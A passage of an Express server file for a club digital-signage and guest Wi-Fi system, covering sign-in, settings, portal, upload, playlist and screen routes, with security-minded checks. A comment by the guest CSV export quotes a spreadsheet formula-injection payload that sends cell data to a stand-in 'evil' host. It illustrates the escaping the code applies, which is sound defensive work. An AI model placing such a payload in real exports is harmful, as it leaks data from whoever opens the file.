        since: screen.takeover.since,
        ...(screen.takeover.mode === 'bingo' ? { bingo: bingoMode.screenBingo() } : {}),
      } : null,
      playlist: playlist
        ? { id: playlist.id, name: playlist.name, showClock: playlist.showClock, ticker: playlist.ticker }
        : null,
      items,
      dashboardUrls: lanUrls(port),
    };
  }

  // ---------- Player (screens) — no login, LAN only ----------
  /**
   * Drop registrations that were never a screen.
   *
   * Any address on the club's network can register a screen id by asking for a
   * manifest, up to MAX_SCREENS, after which a real screen coming back from a
   * reboot is told "too many screens" — a cheap way to leave a clubhouse TV
   * blank. A real screen polls its manifest every minute, so one that asked
   * once, ten minutes ago, and was never renamed, never was one.
   */
  function pruneUnusedScreens() {
    const cutoff = Date.now() - 10 * 60_000;
    store.touch((d) => {
      d.screens = d.screens.filter((s) => {
        const unused = (s.fetches || 0) <= 1 && s.name === s.id && Date.parse(s.createdAt || 0) < cutoff;
        return !unused || hub.isConnected(s.id);
      });
    }, { immediate: true });
  }

  function screenFor(req, { register }) {
    const id = req.params.screenId;
    if (!v.SCREEN_ID_RE.test(id)) throw v.bad('Invalid screen id');
    let screen = data().screens.find((s) => s.id === id);
    if (!screen && register) {
      if (data().screens.length >= MAX_SCREENS) {
        pruneUnusedScreens();
        if (data().screens.length >= MAX_SCREENS) throw new v.HttpError(429, 'Too many screens');
      }
      screen = store.touch(
        (d) => {
          const s = {
            id,
            name: id,
            playlistId: d.settings.defaultPlaylistId,
            rotation: 0,
            createdAt: new Date().toISOString(),
            lastSeen: Date.now(),
            fetches: 1,
          };
          d.screens.push(s);
          return s;
        },
        { immediate: true }
      );
    }
    if (screen) {
      const w = v.int(req.query.w, { min: 0, max: 16384 });
      const h = v.int(req.query.h, { min: 0, max: 16384 });
      store.touch(() => {
        screen.lastSeen = Date.now();
        screen.ip = req.ip;
        screen.fetches = (screen.fetches || 0) + 1;
        screen.userAgent = v.str(req.get('user-agent'), { max: 300 }).slice(0, 300);
        if (w && h) screen.resolution = `${w}×${h}`;
      });
    }
    return screen;
  }

  app.get(
    '/api/player/:screenId/manifest',
    route((req, res) => {
      const screen = screenFor(req, { register: true });
      const playlist = data().playlists.find((p) => p.id === screen.playlistId) || null;
      res.set('Cache-Control', 'no-store').json(buildManifest(playlist, screen));
    })
  );

  app.get(
    '/api/player/:screenId/events',
    route((req, res) => {
      const screen = screenFor(req, { register: false });
      hub.add(req, res, screen ? screen.id : req.params.screenId);
    })
  );

  // ---------- Auth ----------
  app.get('/api/auth/status', (req, res) => {
    const state = setup.setupState(data());
    const setupRequired = state.setupRequired;
    res.set('Cache-Control', 'no-store').json({
      setupRequired,
      authenticated: isAuthed(req),
      clubName: data().settings.clubName,
      // Whether the sign-in box should ask for a username as well as a password,
      // and whether this club still has its shared password to move off (see
      // lib/setup.js).
      stage: state.stage,
      migrationRequired: state.migrationRequired,
      sharedPassword: state.sharedPassword,

      // A freshly flashed card: offer to restore a backup instead of starting again.
      ...(setupRequired ? { restore: backups.setupInfo() } : {}),
    });
  });

  app.post(
    '/api/auth/setup',
    route((req, res) => {
      /* Not simply "is there a password": a club that has moved onto its own
         logins and retired the shared one has no adminHash either, and running
         the wizard again would hand the card to whoever opened the page. */
      if (!setup.setupRequired(data())) throw new v.HttpError(409, 'Already set up');
      const clubName = v.str(req.body.clubName, { max: 80, required: true, field: 'Club name' });
      const password = String(req.body.password || '');
      um.password(password);
      store.mutate((d) => {
        d.settings.clubName = clubName;
        d.settings.adminHash = auth.hashPassword(password);
        const now = new Date().toISOString();
        const welcome = {
          id: newId(),
          type: 'notice',
          name: 'Welcome notice',
          duration: 12,
          content: {
            title: `Welcome to ${clubName}`,
            body: 'This screen is powered by PitchTribe.\nOpen the dashboard to add notices, menus, fixtures, photos and videos.',
            style: 'accent',
          },
          createdAt: now,
          updatedAt: now,
        };
        d.assets.push(welcome);
        const main = {
          id: newId(),
          name: 'Main',
          showClock: true,
          ticker: '',
          items: [{ id: newId(), assetId: welcome.id, enabled: true, duration: null, schedule: v.schedule({}) }],
          createdAt: now,
          updatedAt: now,
        };
        d.playlists.push(main);
        d.settings.defaultPlaylistId = main.id;
        for (const s of d.screens) if (!s.playlistId) s.playlistId = main.id;
      });
      // The guest sign-in page shows the club's name, and the portal cannot
      // read db.json to find it out for itself.
      publishPortalSettings();
      res.set('Set-Cookie', auth.sessionCookie(auth.issueToken(data().settings.sessionSecret), req)).json({ ok: true });
    })
  );

  /* Sign in, by name for a club that has a people list and with the one
     password everyone shared for a club that has not grown one yet. Both end in
     a cookie; only a named sign-in's cookie says whose it is, and only it can be
     signed out on its own (see session() above). */
  app.post(
    '/api/auth/login',
    route((req, res) => {
      if (limiter.blocked(req.ip)) { audit.logLoginLocked(req.ip); throw new v.HttpError(429, 'Too many attempts — wait 15 minutes and try again'); }

      const password = String(req.body.password || '');
      const username = req.body.username === undefined ? '' : um.normalizeUsername(req.body.username);

      /* Asked for by name: that account or nothing. Letting a wrong username
         through on the club's shared password would make every volunteer's
         sign-in box a way in as somebody else. */
      const user = username ? um.findByUsername(data().users, username) : null;
      if (username && !user) auth.burnPasswordTime(password);
      const ok = username
        ? um.verifyUserPassword(user, password)
        : Boolean(data().settings.adminHash) && auth.verifyPassword(password, data().settings.adminHash);

      if (!ok) {
        limiter.fail(req.ip);
        audit.logLoginFailure(req.ip, 'Invalid credentials');

        /* A username nobody has, a suspended account and a wrong password all
           get the same answer: which of the three it was is not something to
           tell a stranger on the clubhouse wifi. */
        throw new v.HttpError(401, username ? 'Wrong username or password' : 'Wrong password');
      }
      limiter.reset(req.ip);
      audit.logLoginSuccess(req.ip, { userId: user?.id || null });


      if (!user) {
        return res.set('Set-Cookie', auth.sessionCookie(auth.issueToken(data().settings.sessionSecret), req)).json({ ok: true });
      }
      // "Last seen" on the people list, and the only thing signing in writes.
      store.touch((d) => {
        um.recordLogin(um.findById(d.users, user.id));
      });
      const token = auth.issueToken(data().settings.sessionSecret, user.id);
      // The dashboard needs mustChangePassword to know to ask for a new one
      // before letting this volunteer get on with anything else.
      res.set('Set-Cookie', auth.sessionCookie(token, req)).json({ ok: true, user: um.publicUser(user) });
    })
  );

  app.post('/api/auth/logout', (req, res) => {
    audit.logLogout(req.ip);
    res.set('Set-Cookie', auth.clearCookie()).json({ ok: true });
  });

  /* Who the dashboard is signed in as. It asks on load to put a name in the
     corner, to decide whether to insist on a new password first, and to grey
     out the controls this person cannot use — `can` is that list, whichever
     kind of session this is. */
  app.get('/api/auth/me', requireAuth, (req, res) => {
    const user = sessionUser(req);
    res.set('Cache-Control', 'no-store').json({
      user: um.publicUser(user),
      /* A shared-password session names nobody, and is the club itself, so it
         gets an owner's rights — the same answer lib/user-routes.js gives it. */
      shared: !user,
      can: user ? um.CAPABILITIES[user.role] || [] : um.CAPABILITIES.owner,
    });
  });

  // ---------- Dashboard API ----------
  const api = express.Router();
  api.use(requireAuth);
  // The address on the QR the Bingo board shows (an admin can set another on
  // the Bingo page). A guest on the club Wi-Fi can reach only the guest portal,
  // which forwards /play/ to here; anyone else uses this Pi's LAN address.
  const guestPortalHost = opts.portalHost || process.env.PORTAL_HOST || '10.42.0.1';
  const defaultJoinUrl = () => {
    if (portalSettings().enabled && portalInstalled()) return `http://${guestPortalHost}/play/`;
    const lan = lanUrls(port).find((url) => !url.includes(`//${guestPortalHost.replace(/\.\d+$/, '.')}`));
    return `${lan || `http://${os.hostname()}.local:${port}/`}play/`;
  };
  const bingoMode = mountBingo({ app, api, store, hub, playHub, dataDir, joinUrl: defaultJoinUrl, dealRandom: opts.dealRandom });

  // Backups: USB stick (via the root helper) and download/restore a file.
  const backups = mountBackupRoutes({
    app, api, dataDir, mediaDir, store, version: pkg.version, maxUploadBytes,
    maxRestoreBytes: opts.maxRestoreBytes,
    setupRequired: () => setup.setupRequired(data()),
    onRestored: () => { configureFeeds(); publishPortalSettings(); },
  });

  // Remote access: switch SSH on or off (via the root helper).
  mountRemoteAccessRoutes({ api, dataDir, limiter, adminHash: (req) => sessionUser(req)?.passwordHash || data().settings.adminHash, hashPassword: opts.hashSshPassword });

  // Power control: reboot or shutdown the Pi (via the root helper).
  mountPowerRoutes({ api, dataDir, limiter, adminHash: (req) => sessionUser(req)?.passwordHash || data().settings.adminHash });

  /* Settings → People: the club's dashboard logins. `currentUser` is how those
     routes find out whose rights to apply — the volunteer the session names, or
     null for a session opened with the club's shared password, which
     lib/user-routes.js treats as the owner it is. Tests override it to sign in
     as somebody without going through the sign-in page. */
  mountUserRoutes({
    api,
    store,
    limiter,
    adminHash: () => data().settings.adminHash,
    currentUser: opts.currentUser || sessionUser,
    audit,
  });

  /* Settings → People, first time through: turn the club's shared password into
     the first owner's own login, and later switch the shared password off. */
  setup.mountSetupRoutes({
    api,
    store,
    limiter,
    adminHash: () => data().settings.adminHash,
    currentUser: opts.currentUser || sessionUser,
    audit,
  });

  // Secure connection (Settings → Secure connection).
  api.get('/tls', (req, res) => res.set('Cache-Control', 'no-store').json(tlsView()));
  api.put(
    '/tls',
    route((req, res) => {
      const redirect = v.bool(req.body.redirect);
      if (redirect && !tlsView().available) throw v.bad('HTTPS is not running on this Pi, so there is nowhere to send people');
      store.mutate((d) => {
        d.settings.httpsRedirect = redirect;
      });
      res.json(tlsView());
    })
  );

  api.get('/state', (req, res) => {
    const d = data();
    res.set('Cache-Control', 'no-store').json({
      version: pkg.version,
      revision: d.revision,
      settings: publicSettings(),
      assets: d.assets.map((a) => ({ ...a, src: mediaUrl(a) })),
      playlists: d.playlists,
      musicLists: d.musicLists,
      screens: d.screens.map(screenView),
      dashboardUrls: lanUrls(port),
      maxUploadMb: Math.round(maxUploadBytes / 1024 / 1024),
      languages: i18n.LANGUAGES.map(({ code, name }) => ({ code, name })),
      sports: { ...sportsView(false), ...(um.can(sessionUser(req), 'settings') || !sessionUser(req) ? { apiToken: data().settings.sports.apiToken } : {}) },
      widgets: um.can(sessionUser(req), 'settings') || !sessionUser(req) ? widgetsView() : { weather: data().settings.widgets.weather, kinds: feeds.widgetKinds },
      tls: tlsView(),
      // Settings → About. A few hundred bytes the root helper left behind last
      // night, read per request so a restart that became due at 03:30 is on the
      // screen the next time someone opens the dashboard.
      osUpdate: osUpdateView(dataDir),
    });
  });

  api.put(
    '/settings',
    route((req, res) => {
      const clubName = v.str(req.body.clubName, { max: 80, required: true, field: 'Club name' });
      const defaultPlaylistId = req.body.defaultPlaylistId || null;
      if (defaultPlaylistId) findOr404(data().playlists, defaultPlaylistId, 'Playlist');
      const language = req.body.language === undefined ? data().settings.language : v.oneOf(req.body.language, i18n.codes, 'en');
      const retitle = clubName !== data().settings.clubName;
      store.mutate((d) => {
        d.settings.clubName = clubName;
        d.settings.defaultPlaylistId = defaultPlaylistId;
        d.settings.language = language;
      });
      if (retitle) configureFeeds(); // the engine only uses the club name; keep its caches otherwise
      if (retitle) publishPortalSettings(); // the guest sign-in page shows the club's name
      res.json(publicSettings());
    })
  );

  api.post(
    '/settings/password',
    route((req, res) => {
      const me = sessionUser(req);
      const next = String(req.body.next || '');
      if (limiter.blocked(req.ip)) throw new v.HttpError(429, 'Too many attempts');
      if (next === req.body.current) throw v.bad('Choose a different password');


      /* A volunteer signed in as themselves changes their own password here —
         the club's shared one is not theirs to change. Their other cookies stop
         working (um.setPassword stamps the account) and this one is replaced, so
         nobody else is signed out and the screens carry on. */
      if (me) {
        if (!um.verifyUserPassword(me, req.body.current)) { limiter.fail(req.ip); audit.logPasswordChange(req.ip, false); throw v.bad('Current password is wrong'); }

        um.password(next, { username: me.username }); // throws before anything is written
        store.touch(
          (d) => {
            um.setPassword(um.findById(d.users, me.id), next);
          },
          { immediate: true }
        );
        limiter.reset(req.ip);
        audit.logPasswordChange(req.ip, true, { userId: me.id });

        return res
          .set('Set-Cookie', auth.sessionCookie(auth.issueToken(data().settings.sessionSecret, me.id), req))
          .json({ ok: true });
      }

      // The club's shared password. Rotating the secret with it signs every
      // shared session out, which is the point: they were all the same login.
      if (!auth.verifyPassword(req.body.current, data().settings.adminHash)) { limiter.fail(req.ip); audit.logPasswordChange(req.ip, false); throw v.bad('Current password is wrong'); }
      um.password(next);

      store.touch(
        (d) => {
          d.settings.adminHash = auth.hashPassword(next);
          d.settings.sessionSecret = crypto.randomBytes(32).toString('hex');
        },
        { immediate: true }
      );
      limiter.reset(req.ip);
      audit.logPasswordChange(req.ip, true);
      res.set('Set-Cookie', auth.sessionCookie(auth.issueToken(data().settings.sessionSecret), req)).json({ ok: true });
    })
  );

  api.put(
    '/settings/sports',
    route((req, res) => {
      const known = new Set(feeds.catalog.map((l) => l.key));
      const leagues = Array.isArray(req.body.leagues) ? [...new Set(req.body.leagues.filter((k) => known.has(k)))] : [];
      const timezone = v.str(req.body.timezone || 'Europe/London', { max: 60, field: 'Timezone' });
      try {
        new Intl.DateTimeFormat('en-GB', { timeZone: timezone });
      } catch {
        throw v.bad('Unknown timezone — use a name like Europe/London');
      }
      store.mutate((d) => {
        Object.assign(d.settings.sports, { enabled: v.bool(req.body.enabled, false), leagues, timezone });
      });
      configureFeeds();
      res.json(sportsView());
    })
  );

  api.put(
    '/settings/widgets',
    route((req, res) => {
      let weather = null;
      const wb = req.body.weather;
      if (wb && typeof wb === 'object') {
        const latitude = num(wb.latitude, -90, 90, null);
        const longitude = num(wb.longitude, -180, 180, null);
        if (latitude === null || longitude === null) throw v.bad('Choose a place for the weather');
        weather = {
          place: v.str(wb.place, { max: 120, field: 'Place' }),
          latitude,
          longitude,
          windUnit: v.oneOf(wb.windUnit, ['mph', 'kmh'], 'mph'),
          provider: v.oneOf(wb.provider, ['metno', 'openmeteo'], 'metno'),
        };
      }
      // Keys stay on the server: they never appear in screen manifests.
      const tb = req.body.trains || {};
      const trains = tb.url || tb.token
        ? { url: tb.url ? v.httpUrl(tb.url) : '', token: v.str(tb.token, { max: 200, field: 'Rail token' }) }
        : null;
      const bodsKey = v.str(req.body.bods && req.body.bods.apiKey, { max: 200, field: 'Bus Open Data key' });
      store.mutate((d) => {
        d.settings.widgets = { weather, wikipedia: v.bool(req.body.wikipedia, true), trains, bods: bodsKey ? { apiKey: bodsKey } : null };
      });
      configureFeeds();
      res.json(widgetsView());
    })
  );

  api.get(
    '/geocode',
    route(async (req, res) => {
      try {
        res.json(await feeds.geocode(v.str(req.query.q, { max: 100 })));
      } catch {
        throw new v.HttpError(502, 'Place search needs an internet connection');
      }
    })
  );

  api.post(
    '/settings/sports/token',
    route((req, res) => {
      store.touch((d) => { d.settings.sports.apiToken = crypto.randomBytes(24).toString('base64url'); }, { immediate: true });
      res.json(sportsView());
    })
  );

  api.post(
    '/sports/refresh',
    route(async (req, res) => {
      await feeds.refresh();
      res.json(sportsView());
    })
  );

  // Guest Wi-Fi portal -------------------------------------------------------
  const portalSettings = () => ({ ...DEFAULT_PORTAL, ...(data().settings.portal || {}) });
  const SSID_RE = /^[\x20-\x7e]{1,32}$/;

  /** Network bits for the root helper (pitchtribe-portal-apply), which a systemd
      path unit runs whenever this file changes. */
  function writePortalNetwork(p) {
    const file = path.join(dataDir, 'portal-network.json');
    const net = {
      enabled: p.enabled, ssid: p.ssid, radio: p.radio, band: p.band, channel: p.channel,
      accessPoints: p.accessPoints, downMbps: p.downMbps, upMbps: p.upMbps,
    };
    let old = null;
    try { old = fs.readFileSync(file, 'utf8'); } catch { /* first time */ }
    const next = `${JSON.stringify(net, null, 2)}\n`;
    if (old !== next) {
      fs.writeFileSync(`${file}.tmp`, next);
      fs.renameSync(`${file}.tmp`, file);
    }
  }

  /** Hand the portal the settings and logo its sign-in page needs.
      It runs as its own user and cannot read db.json — see lib/portal.js. */
  function publishPortalSettings() {
    const p = portalSettings();
    const asset = p.logoAssetId ? data().assets.find((a) => a.id === p.logoAssetId && a.type === 'image' && a.file) : null;
    try {
      writePortalSettings(dataDir, {
        club: data().settings.clubName || 'Our club',
        portal: p,
        logoPath: asset ? path.join(mediaDir, path.basename(asset.file.filename)) : null,
      });
    } catch (err) {
      (opts.log || console.error)('[portal] could not publish the settings:', err.message);
    }
  }

  /** What pitchtribe-portal-apply found the last time it ran (portal-hw.js status). */
  function portalHardware() {
    try { return JSON.parse(fs.readFileSync(path.join(dataDir, 'portal-hardware.json'), 'utf8')); } catch { return null; }
  }

  /** Is the guest Wi-Fi helper on this Pi? Without it these settings are saved
      and never applied, and the dashboard has to say so rather than report
      "Saved — the Wi-Fi updates in a few seconds" and leave the club waiting
      for a network that will never appear. Cards built from the PitchTribe
      image have it; a Pi installed by hand only does with PITCHTRIBE_PORTAL=1. */
  const portalApplyBin = opts.portalApplyBin || process.env.PORTAL_APPLY_BIN || '/usr/local/bin/pitchtribe-portal-apply';
  const portalInstalled = () => fs.existsSync(portalApplyBin);

  api.get('/portal', (req, res) => {
    const files = readPortalFiles(dataDir);
    res.set('Cache-Control', 'no-store').json({
      settings: portalSettings(),
      installed: portalInstalled(),
      hardware: portalHardware(),
      stats: { active: files.active, today: files.today, week: files.week, serviceSeenAt: files.serviceSeenAt, days: files.days },
      guests: { count: files.guests.length, consented: files.guests.filter((g) => g.consent).length },
    });
  });

  api.put(
    '/portal',
    route((req, res) => {
      const b = req.body || {};
      const cur = portalSettings();
      const ssid = v.str(b.ssid ?? cur.ssid, { max: 32, required: true, field: 'Network name' });
      if (!SSID_RE.test(ssid)) throw v.bad('Use plain letters, numbers and punctuation for the network name (up to 32)');
      const accent = /^#[0-9a-f]{6}$/i.test(b.accent || '') ? b.accent : cur.accent;
      const logo = b.logoAssetId ? data().assets.find((a) => a.id === b.logoAssetId && a.type === 'image') : null;
      if (b.logoAssetId && !logo) throw v.bad('Choose a logo from your images');
      const band = v.oneOf(String(b.band ?? cur.band), ['2.4', '5'], '2.4');
      const channels = band === '5' ? [36, 40, 44, 48] : [1, 6, 11];
      const radio = v.oneOf(b.radio ?? cur.radio, ['auto', 'builtin', 'usb', 'off'], 'auto');
      const accessPoints = v.bool(b.accessPoints, cur.accessPoints);
      const enabled = v.bool(b.enabled, cur.enabled);
      if (enabled && radio === 'off' && !accessPoints) throw v.bad('Choose a Wi-Fi radio, or switch on ceiling access points — otherwise there is nothing to broadcast the guest Wi-Fi');
      const next = {
        enabled,
        ssid,
        radio,
        band,
        channel: v.oneOf(Number(b.channel ?? cur.channel), channels, channels[band === '5' ? 0 : 1]),
        accessPoints,
        sessionMinutes: v.int(b.sessionMinutes ?? cur.sessionMinutes, { min: 15, max: 1440, fallback: 120 }),
        downMbps: v.int(b.downMbps ?? cur.downMbps, { min: 1, max: 200, fallback: 10 }),
        upMbps: v.int(b.upMbps ?? cur.upMbps, { min: 1, max: 100, fallback: 3 }),
        headline: v.str(b.headline ?? cur.headline, { max: 120, required: true, field: 'Headline' }),
        message: v.str(b.message ?? cur.message, { max: 1000, field: 'Message' }),
        terms: v.str(b.terms ?? cur.terms, { max: 6000, required: true, field: 'Terms of use' }),
        accent,
        logoAssetId: logo ? logo.id : null,
        redirectUrl: b.redirectUrl ? v.httpUrl(b.redirectUrl) : '',
        collectEmail: v.oneOf(b.collectEmail ?? cur.collectEmail, ['off', 'optional', 'required'], 'off'),
        consentText: v.str(b.consentText ?? cur.consentText, { max: 300, required: true, field: 'Consent wording' }),
      };
      store.touch((d) => { d.settings.portal = next; }, { immediate: true });
      writePortalNetwork(next);
      publishPortalSettings();
      res.json({ settings: next });
    })
  );

  api.get('/portal/guests.csv', (req, res) => {
    const { guests } = readPortalFiles(dataDir);
    // Guests type their own email address, and Excel and Numbers treat a cell
    // starting = + - or @ as a formula — so `=HYPERLINK("http://evil/"&A1)@x.com`
    // runs when a volunteer opens the file. A leading apostrophe makes it text.
    const q = (x) => {
      const s = String(x);
      const risky = /^[=+\-@\t\r]/.test(s);
      return `"${(risky ? `'${s}` : s).replace(/"/g, '""')}"`;
    };
    const rows = [['connected_at', 'email', 'marketing_consent'], ...guests.map((g) => [g.at, g.email, g.consent ? 'yes' : 'no'])];
    res.set({ 'Content-Type': 'text/csv; charset=utf-8', 'Content-Disposition': 'attachment; filename="wifi-guests.csv"', 'Cache-Control': 'no-store' })
      .send(`${rows.map((r) => r.map(q).join(',')).join('\r\n')}\r\n`);
  });

  api.delete('/portal/guests', (req, res) => {
    // Both places: the portal keeps its files in DATA_DIR/portal now, and a
    // card set up before that may still have the old one alongside.
    fs.rmSync(portalFile(dataDir, 'portal-guests.jsonl'), { force: true });
    fs.rmSync(path.join(dataDir, 'portal-guests.jsonl'), { force: true });
    res.json({ ok: true });
  });

  // Splash preview for the dashboard (same renderer the portal uses).
  api.get('/portal/preview', (req, res) => {
    const p = { ...portalSettings(), ...(req.query.accent && /^#[0-9a-f]{6}$/i.test(req.query.accent) ? { accent: req.query.accent } : {}) };
    const logo = p.logoAssetId ? data().assets.find((a) => a.id === p.logoAssetId) : null;
    res.set('Cache-Control', 'no-store').type('html').send(renderSplash({
      club: data().settings.clubName,
      portal: p,
      logoUrl: logo ? mediaUrl(logo) : null,
      css: ['/portal-assets/portal.css', `/api/portal/theme.css?accent=${encodeURIComponent(p.accent)}`],
      preview: true,
    }));
  });
  api.get('/portal/theme.css', (req, res) => res.type('text/css').send(themeCss(req.query.accent || portalSettings().accent)));

  // Assets ------------------------------------------------------------------
  api.post(
    '/assets/upload',
    route(async (req, res) => {
      const mime = String(req.get('content-type') || '').split(';')[0].trim().toLowerCase();
      const kind = MEDIA_TYPES[mime];
      if (!kind) throw new v.HttpError(415, 'Unsupported file type. Use JPG, PNG, GIF, WebP, SVG, MP4, WebM, MOV or MP3.');
      const declared = Number(req.get('content-length') || 0);
      if (declared > maxUploadBytes) throw new v.HttpError(413, 'File is too large');
      let originalName = 'Upload';
      try {
        originalName = decodeURIComponent(req.get('x-filename') || 'Upload');
      } catch {
        /* keep default */
      }
      const [type, ext] = kind;
      const id = newId();
      const filename = `${id}${ext}`;
      const final = path.join(mediaDir, filename);
      const tmp = `${final}.part`;
      let size = 0;
      const counter = new Transform({
        transform(chunk, _enc, cb) {
          size += chunk.length;
          if (size > maxUploadBytes) cb(new v.HttpError(413, 'File is too large'));
          else cb(null, chunk);
        },
      });
      try {
        await pipeline(req, counter, fs.createWriteStream(tmp));
      } catch (err) {
        fs.rmSync(tmp, { force: true });
        throw err.status ? err : new v.HttpError(400, 'Upload interrupted');
      }
      if (size === 0) {
        fs.rmSync(tmp, { force: true });
        throw v.bad('The file is empty');
      }
      if (type === 'audio') {
        const head = Buffer.alloc(3);
        const fd = fs.openSync(tmp, 'r');
        try { fs.readSync(fd, head, 0, head.length, 0); } finally { fs.closeSync(fd); }
        // MP3 commonly begins with an ID3 tag; tagless files begin with an MPEG frame sync.
        if (!(head.toString('ascii') === 'ID3' || (head[0] === 0xff && (head[1] & 0xe0) === 0xe0))) {
          fs.rmSync(tmp, { force: true });
          throw v.bad('This file does not appear to be an MP3 audio file');
        }
      }
      fs.renameSync(tmp, final);
      const now = new Date().toISOString();
      const name = originalName.replace(/\.[a-z0-9]{2,5}$/i, '').slice(0, 120) || 'Upload';
      const asset = {
        id,
        type,
        ...sanitizeAsset(type, { name, duration: req.query.duration }),
        file: { filename, mime, size, originalName: originalName.slice(0, 200) },
        createdAt: now,
        updatedAt: now,
      };
      store.mutate((d) => d.assets.push(asset));
      res.status(201).json({ ...asset, src: mediaUrl(asset) });
    })
  );

  api.post(
    '/assets',
    route((req, res) => {
      const type = req.body.type;
      if (!TEXT_TYPES.includes(type)) throw v.bad('Unknown content type');
      const now = new Date().toISOString();
      const asset = { id: newId(), type, ...sanitizeAsset(type, req.body), createdAt: now, updatedAt: now };
      const playlistId = req.body.addToPlaylist;
      const playlist = playlistId ? findOr404(data().playlists, playlistId, 'Playlist') : null;
      store.mutate((d) => {
        d.assets.push(asset);
        if (playlist && asset.type !== 'audio') playlist.items.push({ id: newId(), assetId: asset.id, enabled: true, duration: null, schedule: v.schedule({}) });
      });
      res.status(201).json(asset);
    })
  );

  api.patch(
    '/assets/:id',
    route((req, res) => {
      const asset = findOr404(data().assets, req.params.id, 'Content');
      const next = sanitizeAsset(asset.type, req.body, asset);
      store.mutate(() => Object.assign(asset, next, { updatedAt: new Date().toISOString() }));
      res.json({ ...asset, src: mediaUrl(asset) });
    })
  );

  api.delete(
    '/assets/:id',
    route((req, res) => {
      const asset = findOr404(data().assets, req.params.id, 'Content');
      store.mutate((d) => {
        d.assets = d.assets.filter((a) => a.id !== asset.id);
        for (const p of d.playlists) p.items = p.items.filter((it) => it.assetId !== asset.id);
        for (const list of d.musicLists) list.tracks = list.tracks.filter((id) => id !== asset.id);
      });
      if (asset.file) fs.rmSync(path.join(mediaDir, path.basename(asset.file.filename)), { force: true });
      res.json({ ok: true });
    })
  );

  // Playlists ---------------------------------------------------------------
  api.post(
    '/playlists',
    route((req, res) => {
      const now = new Date().toISOString();
      const playlist = {
        id: newId(),
        ...sanitizePlaylist({ ...req.body, items: [] }, { items: [] }),
        createdAt: now,
        updatedAt: now,
      };
      store.mutate((d) => {
        d.playlists.push(playlist);
        if (!d.settings.defaultPlaylistId) d.settings.defaultPlaylistId = playlist.id;
      });
      res.status(201).json(playlist);
    })
  );

  api.put(
    '/playlists/:id',
    route((req, res) => {
      const playlist = findOr404(data().playlists, req.params.id, 'Playlist');
      const next = sanitizePlaylist(req.body, playlist);
      store.mutate(() => Object.assign(playlist, next, { updatedAt: new Date().toISOString() }));
      res.json(playlist);
    })
  );

  api.delete(
    '/playlists/:id',
    route((req, res) => {
      const playlist = findOr404(data().playlists, req.params.id, 'Playlist');
      store.mutate((d) => {
        d.playlists = d.playlists.filter((p) => p.id !== playlist.id);
        const fallback = d.playlists[0]?.id ?? null;
        if (d.settings.defaultPlaylistId === playlist.id) d.settings.defaultPlaylistId = fallback;
        for (const s of d.screens) if (s.playlistId === playlist.id) s.playlistId = d.settings.defaultPlaylistId;
      });
      res.json({ ok: true });
    })
  );

  // Music lists --------------------------------------------------------------
  api.post('/music-lists', route((req, res) => {
    const now = new Date().toISOString();
    const list = { id: newId(), ...sanitizeMusicList({ ...req.body, tracks: req.body.tracks || [] }), createdAt: now, updatedAt: now };
    store.mutate((d) => d.musicLists.push(list));
    res.status(201).json(list);
  }));
  api.put('/music-lists/:id', route((req, res) => {
    const list = findOr404(data().musicLists, req.params.id, 'Music list');
    const next = sanitizeMusicList(req.body, list);
    store.mutate(() => Object.assign(list, next, { updatedAt: new Date().toISOString() }));
    res.json(list);
  }));
  api.delete('/music-lists/:id', route((req, res) => {
    findOr404(data().musicLists, req.params.id, 'Music list');
    store.mutate((d) => {
      d.musicLists = d.musicLists.filter((list) => list.id !== req.params.id);
      for (const screen of d.screens) if (screen.musicListId === req.params.id) screen.musicListId = null;
    });
    res.json({ ok: true });
  }));

  // Screens -----------------------------------------------------------------
  const TAKEOVER_MODES = ['bingo'];
  const takeoverFrom = (mode) => {
    if (mode === null || mode === '') return null;
    if (!TAKEOVER_MODES.includes(mode)) throw v.bad('Unknown screen mode');
    return { mode, since: new Date().toISOString() };
  };

  // Put several screens (all of them when no ids are given) into a live mode,
  // or back to their playlists with mode: null.
  api.post(
    '/screens/takeover',
    route((req, res) => {
      const takeover = takeoverFrom(req.body.mode ?? null);
      const ids = req.body.screenIds;
      if (ids !== undefined && (!Array.isArray(ids) || ids.length > MAX_SCREENS)) throw v.bad('Choose screens from the list');
      const screens = ids === undefined ? data().screens : ids.map((id) => findOr404(data().screens, String(id), 'Screen'));
      store.mutate(() => { for (const s of screens) s.takeover = takeover; });
      res.json({ screens: screens.map(screenView) });
    })
  );

  api.patch(
    '/screens/:id',
    route((req, res) => {
      const screen = findOr404(data().screens, req.params.id, 'Screen');
      const update = {};
      if (req.body.name !== undefined) update.name = v.str(req.body.name, { max: 80, required: true, field: 'Screen name' });
      if (req.body.playlistId !== undefined) {
        update.playlistId = req.body.playlistId || null;
        if (update.playlistId) findOr404(data().playlists, update.playlistId, 'Playlist');
      }
      if (req.body.musicListId !== undefined) {
        update.musicListId = req.body.musicListId || null;
        if (update.musicListId) findOr404(data().musicLists, update.musicListId, 'Music list');
      }
      if (req.body.musicEnabled !== undefined) update.musicEnabled = v.bool(req.body.musicEnabled);
      if (req.body.musicVolume !== undefined) update.musicVolume = v.int(req.body.musicVolume, { min: 0, max: 100 });
      if (req.body.musicSchedule !== undefined) update.musicSchedule = v.schedule(req.body.musicSchedule);
      if (req.body.rotation !== undefined) update.rotation = v.oneOf(Number(req.body.rotation), ROTATIONS, 0);
      if (req.body.language !== undefined) update.language = v.oneOf(req.body.language, i18n.codes, '');
      if (req.body.takeover !== undefined) {
        const mode = req.body.takeover && typeof req.body.takeover === 'object' ? req.body.takeover.mode : req.body.takeover;
        update.takeover = takeoverFrom(mode ?? null);
      }
      store.mutate(() => Object.assign(screen, update));
      res.json(screenView(screen));
    })
  );

  api.delete(
    '/screens/:id',
    route((req, res) => {
      const screen = findOr404(data().screens, req.params.id, 'Screen');
      store.mutate((d) => {
        d.screens = d.screens.filter((s) => s.id !== screen.id);
      });
      res.json({ ok: true });
    })
  );

  api.post(
    '/screens/:id/command',
    route((req, res) => {
      const screen = findOr404(data().screens, req.params.id, 'Screen');
      const command = v.oneOf(req.body.command, ['identify', 'reload', 'music'], null);
      if (!command) throw v.bad('Unknown command');
      const actions = ['play', 'pause', 'stop', 'previous', 'next', 'seek'];
      const action = command === 'music' ? v.oneOf(req.body.action, actions, null) : null;
      if (command === 'music' && !action) throw v.bad('Unknown music action');
      const seconds = action === 'seek' ? v.int(req.body.seconds, { min: 0, max: 86400 }) : undefined;
      const delivered = hub.send(screen.id, command, command === 'music' ? { action, seconds } : { name: screen.name, id: screen.id });
      res.json({ delivered });
    })
  );

  // Preview any playlist in a browser tab without registering a screen.
  api.get(
    '/preview/:playlistId/manifest',
    route((req, res) => {
